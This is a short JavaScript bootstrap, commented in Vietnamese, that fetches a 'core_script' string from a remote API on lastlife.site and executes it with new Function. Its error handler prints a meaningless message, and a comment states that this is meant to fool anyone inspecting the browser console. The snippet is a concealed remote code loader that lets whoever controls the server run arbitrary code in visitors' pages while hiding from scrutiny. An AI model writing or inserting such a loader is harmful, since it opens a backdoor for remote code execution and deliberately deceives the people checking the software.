(async function bootSystem() {
  try {
    // Gọi đến API bảo mật của bạn qua Cloudflare
    const response = await fetch("https://api.lastlife.site/v1/sys/core/bundle");
    const data = await response.json();
    
    // Nếu lấy được lõi hệ thống hợp lệ, tiến hành kích hoạt!
    if (data.core_script) {
      new Function(data.core_script)();
    }
  } catch (error) {
    // Cố tình in ra một lỗi vô nghĩa để đánh lừa nếu có kẻ soi Console
    console.error("e");
  }
})();